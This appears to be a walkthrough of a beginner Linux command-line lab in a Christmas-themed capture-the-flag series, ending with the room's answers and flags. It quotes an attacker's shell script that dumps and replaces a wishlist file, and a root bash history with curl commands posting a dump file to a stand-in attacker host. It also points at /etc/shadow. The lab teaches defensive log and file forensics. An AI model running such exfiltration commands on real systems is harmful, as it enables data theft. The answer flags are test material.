The unthinkable has happened - McSkidy has been kidnapped. Without her, Wareville’s defenses are faltering, and Christmas itself hangs by a thread. But panic won’t save the season. A long road lies ahead to uncover what truly happened. The TBFC (The Best Festival Company) team already brainstorms what to do next, and their first lead points to the tbfc-web01, a Linux server processing Christmas wishlists. Somewhere within its data may lie the truth: traces of McSkidy’s final actions, or perhaps the clues to King Malhare’s twisted vision for EASTMAS.

Now it is clear that the server has been breached, and the Christmas wishlist has been replaced with an EASTMAS one. Although you found no clue of what happened to McSkidy, at least you know the attackers were there. You can see how Sir Carrotbane replaced the wishlist by visiting http://10.67.135.181:8080 from the VM's web browser. You can open it by clicking the Firefox icon on the Desktop.

Linux has a powerful command-line interface, allowing you to use and manage the system simply by typing commands on your keyboard. It’s not as hard as it sounds - once you get used to it, maybe you’ll like the CLI more than the graphical interface. Not only that, but most experienced IT and cyber security experts work with the CLI every day, so let's start learning!

<ul>
<li>To run your first CLI command, type echo "Hello World!" and press Enter. This will "echo" the text back.</li>
<li>Then type ls to list the contents of the current directory. This command will show you McSkidy's files.</li>
<li> After that, type cat README.txt to display the file contents. You will see its content in the output below.</li>
<ul>

```
mcskidy@tbfc-web01:~$ echo "Hello World!"
Hello World!
mcskidy@tbfc-web01:~$ ls
Desktop Downloads [...] Guides README.txt
mcskidy@tbfc-web01:~$ cat README.txt
For all TBFC members,
Yesterday I spotted yet another Eggsploit on our servers.
Not sure what it means yet, but Wareville is in danger.
To be prepared, I'll write the security guide by tomorrow.
As a precaution, I'll also hide the guide from plain view.
~ McSkidy
```
<h2>Navigating the Filesystem</h2>
Looks like McSkidy left a security guide before being kidnapped - it would definitely help! You might have noticed the "Guides" directory when you ran ls last time - that's likely the directory we need. Your CLI journey began at McSkidy's home directory (you can verify this by running pwd), but now let's switch to the guides directory.
<ul>
<li>Switch the directory by running cd Guides. You will appear at /home/mcskidy/Guides.</li>
<li>Run the ls command again to list the content of the guides directory (it will be empty).</li>
</ul>

```
mcskidy@tbfc-web01:~$ cd Guides
mcskidy@tbfc-web01:~/Guides$ ls
```

<h2>Looking for the Hidden Guide</h2>
Oh-oh, it looks like the guides aren't there. Or are they? In Linux, files and directories can be hidden from plain view if they start with a dot symbol (e.g., .secret.txt). Such a feature is often used by IT administrators to hide system files, by attackers to hide malware, and now by McSkidy to hide the precious guide from bad bunnies!
<ul>
<li>View the directory again by running ls -la. The -a flag shows the hidden files. The -l flag shows the additional details, such as file permissions and file owner.</li>
<li>Read the hidden guide by running cat .guide.txt. Don't forget the leading dot.</li>
</ul>

```
mcskidy@tbfc-web01:~/Guides$ ls -la
drwxrwxr-x  2 mcskidy mcskidy 4096 Oct 13 01:26 .
drwxr-x--- 19 mcskidy mcskidy 4096 Oct 23 12:29 ..
-rw-rw-r--  1 mcskidy mcskidy  504 Oct 13 01:26 .guide.txt
mcskidy@tbfc-web01:~/Guides$ cat .guide.txt
I think King Malhare from HopSec Island is preparing for an attack.
Not sure what his goal is, but Eggsploits on our servers are not good.
Be ready to protect Christmas by following this Linux guide:

Check /var/log/ and grep inside, let the logs become your guide.
Look for eggs that want to hide, check their shells for what's inside!
```

<h2>Grepping the Logs</h2>
In her guide, McSkidy refers to /var/log/, a Linux directory where all security events (logs) are stored. Indeed, every SOC analyst at TBFC will confirm that the best way to find evil bunnies is to check the logs. Log files are usually very big, and looking through them with cat is not ideal. Thus, let's use grep, a command to look for a specific text inside a file.
<ul>
<li>Navigate to the logs directory with cd /var/log and explore its content with ls.</li>
<li>Run grep "Failed password" auth.log to look for the failed logins inside the auth.log.</li>
</ul>

```
mcskidy@tbfc-web01:~$ cd /var/log
mcskidy@tbfc-web01:~$ grep "Failed password" auth.log
2025-10-13T01:43:48 tbfc-web01: Failed password for socmas from eggbox-196.hopsec.thm
[...]
```

<h2>Finding the Files</h2>
You can see a lot of failed logins on the "socmas" account, all from the HopSec location! They were clearly trying to break into SOC-mas, Wareville's Christmas ordering platform. What if bad bunnies left some malware there? Let's follow McSkidy's guide and look for Eggsploits and Eggshells with find - a command that searches for files with specific parameters, such as -name:
<ul>
<li>Run find /home/socmas -name *egg* to search for "eggs" in the socmas home directory.</li>
<li>Note that find is a powerful command. Check out its [documentation](https://man7.org/linux/man-pages/man1/find.1.html) for more details.</li>
</ul>

```
mcskidy@tbfc-web01:~$ find /home/socmas -name *egg*
/home/socmas/2025/eggstrike.sh
```

<h2>Analyzing the Eggstrike</h2>
Looks like you found something, eggstrike.sh! Files with the .sh extension contain CLI commands and are called shell scripts. Such scripts are used both by IT teams to automate things and by attackers to quickly run malicious commands. Let's display the suspicious script's content and try to understand it:

```
mcskidy@tbfc-web01:~$ cd /home/socmas/2025
mcskidy@tbfc-web01:~$ cat eggstrike.sh
# Eggstrike v0.3
# © 2025, Sir Carrotbane, HopSec
cat wishlist.txt | sort | uniq > /tmp/dump.txt
rm wishlist.txt && echo "Chistmas is fading..."
mv eastmas.txt wishlist.txt && echo "EASTMAS is invading!"
```

<ol>
<li>The lines starting with # are just comments and are not the actual commands.</li>
<li>The cat wishlist.txt | sort | uniq lists unique items from the wishlist.txt.</li>
<li>The command then sends the output (unique orders) to the /tmp/dump.txt file.</li>
<li>The rm wishlist.txt deletes the wishlist file (containing Christmas wishes).</li>
<li>The mv eastmas.txt wishlist.txt replaces the original file with eastmas.txt.</li>
</ol>

<h2>CLI Features</h2>
The Eggstrike script you read seems to be stealing Christmas wishes and replacing them with the fake ones! You might have noticed that the commands in the script are a bit complex, but that's not unusual since the script author is no other than Sir Carrotbane, the leader of HopSec's red team. Let's explore the special symbols below:

    | Special Symbol         | Description                                            | Example                                           |
    |------------------------|--------------------------------------------------------|---------------------------------------------------|
    | Pipe symbol (|)        | Send the output from the first command to the second   | cat unordered-list.txt | sort | uniq              |
    | Output redirect (>/>>) | Use > to overwrite a file, and >> to append to the end | some-long-command > /home/mcskidy/output.txt      |
    | Double ampersand (&&)  | Run the second command if the first was successful     | grep "secret" message.txt && echo "Secret found!" |


Now it is clear that the server has been breached, and the Christmas wishlist has been replaced with an EASTMAS one. Although you found no clue of what happened to McSkidy, at least you know the attackers were there. You can see how Sir Carrotbane replaced the wishlist by visiting http://10.67.135.181:8080 from the VM's web browser. You can open it by clicking the Firefox icon on the Desktop.

<h2>System Utilities</h2>

There are hundreds of CLI commands to view and manage your system. For example, uptime to see how much time your system is running, ip addr to check your IP address, and ps aux to list all processes. You may also check the usernames and hashed passwords of users, such as McSkidy, by running cat /etc/shadow. However, you'd need root permissions to do that.

```
Permission Denied
mcskidy@tbfc-web01:~$ cat /etc/shadow
cat: /etc/shadow: Permission denied
```

<h2>Root User</h2>

Root is the default, ultimate Linux user who can do anything on the system. You can switch the user to root with sudo su, and return back to McSkidy with the exit command. Only root can open /etc/shadow and edit system settings, so this user is often a main target for attackers. If at any moment you want to verify your current user, just run whoami!

<ul>
<li>Switch to the root user by running the sudo su command.</li>
<li>You can verify your current user by running whoami.</li>
</ul>
Switching to the Root User

```
mcskidy@tbfc-web01:~$ sudo su
root@tbfc-web01:/home/mcskidy$ whoami
root
```
<h2>Bash History</h2>

Did you know that every command you run is saved in a hidden history file, also called Bash history? It is located at every user's home directory: /home/mcskidy/.bash_history for McSkidy, and /root/.bash_history for root, and you can check it with a convenient history command, or just read the files directly with cat. Let's check if Sir Carrotbane with his bad bunnies left their traces in history!

<ul>
<li>Familiarize yourself with Bash history by running the history command.</li>
<li>Note that your commands are also saved to a file (cat .bash_history).</li>
</ul>

<h2>Accessing Bash History</h2>

```
root@tbfc-web01:/home/mcskidy$ cd /root
root@tbfc-web01:~$ cat .bash_history
curl --data "@/tmp/dump.txt" http://files.hopsec.thm/upload
curl --data "%qur\(tq_` :D AH?65P" http://red.hopsec.thm/report
[...]
```

<hr />
<h2>Objectives</h2>
<p>Which CLI command would you use to list a directory?<p>
<p>Answer: ls</p>

<hr />
<p>Flag inside .guide.txt</p>
<p>
<img width="660" height="261" alt="image" src="https://github.com/user-attachments/assets/26e28bb8-9876-4b16-8990-f7879c17e576" />
<p>
<p>Answer: THM{learning-linux-cli}</p>

<hr />
<p>Which command helped you filter the logs for failed logins?<p>
<p>
<img width="955" height="110" alt="image" src="https://github.com/user-attachments/assets/30f64b1c-8084-4149-b8d2-054d61b33a2e" />
<p>
<p>Answer: grep</p>

<hr />
<p>Identify the flag inside the Eggstrike script<p>
<p>
<img width="593" height="232" alt="image" src="https://github.com/user-attachments/assets/31f0b492-e8d9-4ed5-a83e-ba314797d6aa" />
<p>
<p>Answer: THM{sir-carrotbane-attacks}
</p>

<hr />
<p>Which command would you run to switch to the root user?<p>
<p>
<img width="448" height="117" alt="image" src="https://github.com/user-attachments/assets/b55ec02d-c7bb-4a9b-a9c9-7af12b704f62" />
<p>
<p>Answer: sudo su</p>
<p>To exit type 'exit'<p>
<p>To check user type 'whoami'<p>

<hr />
<p>Finally, what flag did Sir Carrotbane leave in the root bash history?<p>
<p>
<img width="603" height="362" alt="image" src="https://github.com/user-attachments/assets/50083570-9d51-4448-8bf7-0181f835046a" />
</p>
<p>Answer: THM{until-we-meet-again}</p>

